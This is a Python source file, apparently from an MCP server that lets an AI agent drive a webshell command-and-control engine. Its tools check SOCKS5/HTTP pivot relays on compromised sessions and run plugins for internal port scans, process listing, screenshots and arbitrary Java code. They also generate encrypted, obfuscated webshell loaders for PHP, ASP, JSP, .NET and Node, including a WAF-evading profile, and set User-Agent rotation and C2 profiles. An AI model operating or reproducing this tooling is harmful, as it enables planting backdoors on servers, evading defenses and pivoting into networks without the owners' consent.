        targets = [(session_id or "").strip()] if (session_id or "").strip() else api.cached_sessions()
        if not targets:
            return "没有可查询的会话：先 webshell_connect('<目标id>')，或显式传 session_id"
        lines = ["中继状态:"]
        for sid in targets:
            for label, method in (("SOCKS5", "GetSocksRelayStatus"), ("HTTP", "GetHttpRelayStatus")):
                try:
                    st = _as_dict(await api.call_session(method, sid))
                except WebShellError as exc:
                    lines.append(f"  {sid} {label}: 查询失败 {exc}")
                    continue
                remark = str(
                    st.get("remark") or st.get("Remark") or st.get("purpose") or st.get("Purpose") or ""
                ).strip() or "未填写"
                lines.append(
                    "  %s %-5s 运行=%s 监听=%s 连接(总/活)=%s/%s 用途=%s"
                    % (
                        sid,
                        label,
                        st.get("running"),
                        st.get("listenAddr") or "-",
                        st.get("totalConnections", 0),
                        st.get("activeConnections", 0),
                        remark,
                    )
                )
        return _truncate("\n".join(lines))

    # ------------------------------------------------------------------ 插件

    @mcp.tool()
    async def webshell_run_plugin(session_id: str, plugin: str, params: str = "") -> str:
        """执行内置能力（按 plugin 分发到对应的 Sim* / JavaPluginInvoke 方法）。

        Args:
            session_id: 目标 id 或会话 id
            plugin: portscan | process | services | webscan | screen | runtime | drives |
                exec_panel | java_plugin
            params: JSON 对象或空格/逗号分隔的位置参数：
                - portscan: {"hosts":"10.0.0.0/24","ports":"22,80,443","timeout_ms":800}
                - process:  {"keyword":"java"}
                - webscan:  {"path":"/var/www"}
                - java_plugin: {"jar_b64":"...","class_name":"...","method_name":"...","arg":"..."}
                - services / screen / runtime / drives / exec_panel: 不需要参数

        Returns:
            插件输出（截屏类会落盘 PNG 并回路径）。
        """
        api = _get_api()
        name = (plugin or "").strip().lower()
        spec = _PLUGIN_SPECS.get(name)
        if spec is None:
            return f"未知插件 {plugin!r}；可用: {', '.join(sorted(_PLUGIN_SPECS))}"
        try:
            args = _parse_plugin_params(spec, params)
            result = await api.call_session(spec["method"], session_id, *args, timeout=600.0)
        except WebShellError as exc:
            return f"插件 {name} 执行失败: {exc}"
        except json.JSONDecodeError as exc:
            return f"params 不是合法 JSON: {exc}"

        if name == "screen":
            b64 = str(result or "")
            try:
                raw = base64.b64decode(b64)
            except ValueError:
                return _truncate(f"截屏返回的不是合法 Base64: {b64[:200]}")
            out_dir = Path.cwd() / "webshell_screenshots"
            out_dir.mkdir(parents=True, exist_ok=True)
            dest = out_dir / time.strftime("ws_screen_%Y%m%d_%H%M%S.png")
            dest.write_bytes(raw)
            return f"截屏已保存: {dest}（{_human_size(len(raw))}）"

        if isinstance(result, str):
            return _truncate(result)
        return _truncate(json.dumps(result, ensure_ascii=False, indent=2))

    # ------------------------------------------------------------------ 载荷

    @mcp.tool()
    async def webshell_list_payloads(payload: str = "") -> str:
        """列出「脚本类型（payload）」与每种支持的「加密器（cryption）」——生成脚本前先看这个。

        引擎侧接口：GetPayloadNames() / GetCryptionNames(payload)。
        生成脚本（webshell_generate_loader）与登记目标（webshell_add_target）里的
        `payload` / `cryption` 两个字段，取值必须来自本工具输出的清单。

        Args:
            payload: 留空=列出全部类型的总表；填某个类型（如 PhpDynamicPayload），
                返回该类型的详细信息与一条可直接改用的生成调用模板。

        Returns:
            总表（类型 | 语言 | 落地扩展名 | 密钥要求 | 支持的加密器）或单类型详情。
        """
        api = _get_api()
        engine_ok = True
        try:
            names = [str(x) for x in (_as_list(await api.rpc("GetPayloadNames")) or [])]
        except WebShellError:
            names = []
            engine_ok = False
        names = names or list(PAYLOAD_META.keys())

        cryptions: dict[str, list[str]] = {}
        for name in names:
            got: list[str] = []
            if engine_ok:
                try:
                    got = [str(x) for x in (_as_list(await api.rpc("GetCryptionNames", name)) or [])]
                except WebShellError:
                    got = []
            cryptions[name] = got or list(_PAYLOAD_CRYPTIONS_FALLBACK.get(name, ()))

        want = (payload or "").strip()
        if want:
            match = next((n for n in names if n.lower() == want.lower()), "")
            if not match:
                return (
                    f"未知脚本类型: {want}\n可用: {', '.join(names)}\n"
                    "（不带参数调用 webshell_list_payloads() 看总表）"
                )
            meta = PAYLOAD_META.get(match, {})
            lines = [f"脚本类型: {match}"]
            if meta:
                lines += [
                    f"  产物语言: {meta.get('lang', '?')}",
                    f"  落地扩展名: {meta.get('ext', '?')}",
                    f"  密钥 secret_key: {meta.get('secret_key', '?')}",
                    f"  编码 encoding: {meta.get('encoding', 'UTF-8 / GBK')}",
                ]
                if meta.get("extra"):
                    lines.append(f"  专属参数: {meta['extra']}")
                if meta.get("note"):
                    lines.append(f"  说明: {meta['note']}")
            lines.append(f"  支持的加密器（{len(cryptions[match])} 个）:")
            for c in cryptions[match]:
                lines.append(f"    - {c}")
            first = cryptions[match][0] if cryptions[match] else "PHP_XOR_BASE64"
            if _is_node_payload(match):
                tail = "js"
            else:
                tail = (meta.get("ext", "").split(" ")[0] or ".php").lstrip(".") or "php"
            if match == "JavaDynamicPayload":
                extra_hint = '      jsp_loader_suffix="jsp", jsp_ws_namespace="jakarta", jsp_obfuscation="off",'
            else:
                extra_hint = '      # 其余参数按需: encoding="UTF-8" / loader_profile="compact"'
            lines += [
                "",
                "生成调用模板（把 url/password/secret_key 换成实际值）:",
                "  webshell_generate_loader(",
                f'      payload="{match}", cryption="{first}",',
                '      password="PASS", secret_key="SECRET",',
                f'      url="http://TARGET/shell.{tail}",',
                extra_hint,
                "  )",
            ]
            return _truncate("\n".join(lines))

        lines = [
            f"脚本类型（payload）共 {len(names)} 个；加密器（cryption）取自引擎: "
            + ("在线" if engine_ok else "离线（展示内置兜底表）"),
            "类型 | 语言 | 落地 | 密钥 | 加密器",
            "-" * 118,
        ]
        for name in names:
            meta = PAYLOAD_META.get(name, {})
            lines.append(
                "%-22s | %-12s | %-24s | %-6s | %d 个: %s"
                % (
                    name,
                    _brief(meta.get("lang", "?"), 12),
                    _brief(meta.get("ext", "?"), 24),
                    "必填" if "必填" in meta.get("secret_key", "必填") else "可选",
                    len(cryptions[name]),
                    ", ".join(cryptions[name]),
                )
            )
        lines += [
            "",
            "要点：",
            "  1) payload 选语言，cryption 选协议族（XOR/AES/GZIP/图片/raw）；C# 的 _ASHX / ASMX_* 决定落地为 .ashx/.asmx。",
            "  2) secret_key 除 PHP_EVAL_XOR_BASE64 外都必填；encoding 只影响页面编码（UTF-8/GBK）。",
            "  3) Java 额外三件套：jsp_loader_suffix / jsp_ws_namespace / jsp_obfuscation。",
            "  4) Node 是完整脚本（node shell.js PORT），cryption 可省（默认 NODE_AES_BASE64）。",
            "",
            "下一步: webshell_list_payloads('<类型>') 看详情与调用模板；"
            "或 webshell_generate_loader(...) 直接生成。",
        ]
        return _truncate("\n".join(lines))

    @mcp.tool()
    async def webshell_generate_loader(
        payload: str,
        cryption: str,
        password: str,
        url: str = "",
        secret_key: str = "",
        encoding: str = "",
        output_path: str = "",
        jsp_loader_suffix: str = "",
        jsp_ws_namespace: str = "",
        jsp_obfuscation: str = "",
        loader_profile: str = "",
        save_on_console: bool = False,
    ) -> str:
        """生成服务端载荷（loader）并存到 MCP 本机（RPC: PayloadLoaderDownloadFromForm(form)）。

        两个必填选择项就是「脚本类型 + 加密器（协议）」——先用 `webshell_list_payloads()` 看清单：

        脚本类型 payload → 产物语言 / 落地扩展名 / 支持的加密器 cryption：
          PhpDynamicPayload    PHP          .php            PHP_XOR_BASE64 | PHP_XOR_RAW |
                                                            PHP_EVAL_XOR_BASE64 | PHP_AES_XOR_BASE64
          AspDynamicPayload    ASP(VBS)     .asp            ASP_XOR_BASE64 | ASP_BASE64 | ASP_XOR_RAW |
                                                            ASP_RAW | ASP_EVAL_BASE64
          JavaDynamicPayload   Java(JSP)    .jsp / .jspx    JAVA_AES_BASE64 | JAVA_AES_BASE64Ex |
                                                            JAVA_AES_RAW | JAVA_GZIP | JAVA_XOR_IMAGE
          CShapDynamicPayload  C#(.NET)     .aspx/.ashx/.asmx
                                                            CSHAP_AES_BASE64(_Ex) | CSHAP_AES_RAW |
                                                            CSHAP_GZIP | CSHAP_XOR_IMAGE |
                                                            CSHAP_ASMX_AES_BASE64(_Ex) | CSHAP_ASMX_XOR_IMAGE |
                                                            CSHAP_AES_BASE64_ASHX | CSHAP_AES_RAW_ASHX |
                                                            CSHAP_GZIP_ASHX | CSHAP_XOR_IMAGE_ASHX |
                                                            CSHAP_EVAL_AES_BASE64(_ASHX)
          NodeDynamicPayload   Node.js      .js             NODE_AES_BASE64 | NODE_XOR_BASE64

        Args:
            payload: 脚本类型（取值见上表；权威列表是 webshell_rpc('GetPayloadNames')）
            cryption: 加密器/协议（必须属于该 payload；权威列表是
                webshell_rpc('GetCryptionNames', ['<payload>'])，留空时 Node 自动补 NODE_AES_BASE64）
            password: 连接密码（引擎强校验，不能为空）
            url: 目标 shell 的最终 URL（必填，脚本里内嵌的反连地址就是它；
                例如 http://target/shell.php、https://target/ws/shell.jsp）
            secret_key: 密钥（除 PHP_EVAL_XOR_BASE64 外都必填）
            encoding: 目标页面编码 UTF-8 / GBK，留空用引擎默认
            output_path: 本机保存路径；留空=webshell_payloads/<服务端建议名>
                （服务端建议名形如 a1b2c3d4_phpdynamicpayload_php_xor_base64.php）
            jsp_loader_suffix: 仅 Java：jsp（默认）| jspx
            jsp_ws_namespace: 仅 Java：javax（Tomcat 9-）| jakarta（Tomcat 10+）
            jsp_obfuscation: 仅 Java：off/unicode/decimal/hex/xml/random/double（后四者仅 jspx）
            loader_profile: compact=体积小、WAF 友好（不支持 C2 Profile）；留空=完整形态
            save_on_console: True=额外在控制台机器再存一份（会重新生成一次，慢）

        Returns:
            落盘路径、字节数与服务端建议文件名。
        """
        api = _get_api()
        payload_name = (payload or "").strip()
        cryp = (cryption or "").strip()
        if not payload_name:
            return "payload 不能为空"
        if not cryp:
            # Node 载荷允许省略 cryption（默认 AES），其余载荷仍要求显式指定。
            if not _is_node_payload(payload_name):
                return "cryption 不能为空"
            cryp = NODE_DEFAULT_CRYPTION
        form: dict[str, Any] = {
            "id": "",
            "url": (url or "").strip(),
            "password": password or "",
            "secretKey": secret_key or "",
            "payload": payload_name,
            "cryption": cryp,
            "encoding": (encoding or "").strip(),
        }
        for key, value in (
            ("jspLoaderSuffix", jsp_loader_suffix),
            ("jspWsNamespace", jsp_ws_namespace),
            ("jspObfuscation", jsp_obfuscation),
            ("loaderProfile", loader_profile),
        ):
            if (value or "").strip():
                form[key] = value.strip()
        try:
            dl = _as_dict(await api.rpc("PayloadLoaderDownloadFromForm", form, timeout=300.0))
        except WebShellError as exc:
            return f"生成失败: {exc}"
        b64 = str(dl.get("contentBase64") or "")
        if not b64:
            return f"生成失败：服务端未返回内容 {json.dumps(dl, ensure_ascii=False)[:300]}"
        try:
            raw = base64.b64decode(b64)
        except ValueError as exc:
            return f"loader Base64 解码失败: {exc}"
        name = str(dl.get("fileName") or f"loader_{payload_name}.bin")
        dest = Path(output_path).expanduser() if (output_path or "").strip() else (
            Path.cwd() / "webshell_payloads" / Path(name).name
        )
        try:
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(raw)
        except OSError as exc:
            return f"写入本机失败: {exc}"
        lines = [
            f"载荷已生成: {dest}",
            f"  字节数: {len(raw)}  服务端建议名: {name}",
            f"  载荷/加密器: {payload_name} / {cryp}",
        ]
        if save_on_console:
            try:
                console_path = await api.rpc("GeneratePayloadLoaderByForm", form, timeout=300.0)
                lines.append(f"  控制台侧落盘: {console_path}（会再生成一次）")
            except WebShellError as exc:
                lines.append(f"  控制台侧落盘失败（不影响本机文件）: {exc}")
        return "\n".join(lines)

    # ------------------------------------------------------------------ 设置

    @mcp.tool()
    async def webshell_settings(action: str = "list", key: str = "", value: str = "") -> str:
        """读写引擎设置（RPC: ListAllSettings / GetSetting / SetSetting / ProgramDefaultReqWrap）。

        Args:
            action: list=列出全部设置 | get=读一个键 | set=写一个键 | defaults=程序内置默认 Req
                包装 | ua=全局 User-Agent 现状（globalUserAgentMode/FixedID/Custom + 内置 UA 池）
            key: action=get/set 时的配置键，如 defaultReqLeft / defaultReqRight / defaultReqLRMode /
                globallHttpHeader（全局请求头，含 UA）/ globalUserAgentMode（rotate|fixed|custom）/
                globalUserAgentFixedID / globalUserAgentCustom / defaultC2Profile / globalProxyType
            value: action=set 时的新值（一律按字符串写入）

        Returns:
            当前设置或写入结果。
        """
        api = _get_api()
        act = (action or "list").strip().lower()
        try:
            if act == "list":
                rows = await api.rpc("ListAllSettings")
                rows = rows if isinstance(rows, list) else []
                if not rows:
                    return "引擎没有返回任何设置项"
                lines = [f"引擎设置 {len(rows)} 项:"]
                for row in rows:
                    row = _as_dict(row)
                    lines.append(f"  {row.get('key', '?'):32s} = {_brief(row.get('value'), 120)}")
                return _truncate("\n".join(lines))
            if act == "get":
                if not (key or "").strip():
                    return "action=get 需要 key"
                val = await api.rpc("GetSetting", key.strip())
                return f"{key.strip()} = {val}"
            if act == "set":
                if not (key or "").strip():
                    return "action=set 需要 key"
                await api.rpc("SetSetting", key.strip(), str(value))
                return f"已写入 {key.strip()} = {_brief(value, 200)}"
            if act in ("defaults", "reqwrap"):
                data = _as_dict(await api.rpc("ProgramDefaultReqWrap"))
                lines = ["程序内置默认 Req 包装:"]
                for k, v in data.items():
                    lines.append(f"  {k}: {_brief(v, 400)}")
                return _truncate("\n".join(lines))
            if act == "ua":
                lines = ["全局 User-Agent 现状:"]
                for k in ("globalUserAgentMode", "globalUserAgentFixedID", "globalUserAgentCustom"):
                    try:
                        lines.append(f"  {k:24s} = {await api.rpc('GetSetting', k)}")
                    except WebShellError as exc:
                        lines.append(f"  {k:24s} 读取失败: {exc}")
                try:
                    pool = await api.rpc("ListBuiltinUserAgents")
                    pool = pool if isinstance(pool, list) else []
                    lines.append(f"  内置 UA 池: {len(pool)} 条")
                    for item in pool[:10]:
                        item = _as_dict(item)
                        lines.append(f"    - {item.get('id', '?'):12s} {_brief(item.get('value'), 90)}")
                except WebShellError as exc:
                    lines.append(f"  内置 UA 池读取失败: {exc}")
                return _truncate("\n".join(lines))
        except WebShellError as exc:
            return f"设置操作失败: {exc}"
        return f"未知 action {action!r}；可用: list / get / set / defaults / ua"

    # ------------------------------------------------------------------ 逃生口

    @mcp.tool()
    async def webshell_rpc(method: str, args: Optional[list] = None) -> str:
        """通用 RPC 逃生口：直接调用引擎白名单里的任意方法（工具少、能力全）。

        只允许 `easyshell_server/internal/morelian/backend/api/web_rpc_allowlist.go` 里的
        178 个方法；方法名大小写敏感，参数按 Go 签名位置顺序传（见各方法的 Go 定义）。

        Args:
            method: 方法名，如 ListGroups / SimChmodFile / SimCreateZip / ExportShellShareLink
            args: 位置参数列表；无参方法传 [] 或省略

        Returns:
            引擎返回的 result（JSON 文本，超长截断）。
        """
        api = _get_api()
        try:
            result = await api.rpc(method, *(args or []), timeout=600.0)
        except WebShellMethodError as exc:
            return str(exc)
        except WebShellError as exc:
            return f"调用失败: {exc}"
        if isinstance(result, str):
            return _truncate(result)
        return _truncate(json.dumps(result, ensure_ascii=False, indent=2))


def fallback_allowlist_size() -> int:
    """自检辅助：内置兜底白名单条数（应与 Go 白名单 178 一致）。"""
    from webshell_api import FALLBACK_ALLOWLIST

    return len(FALLBACK_ALLOWLIST)
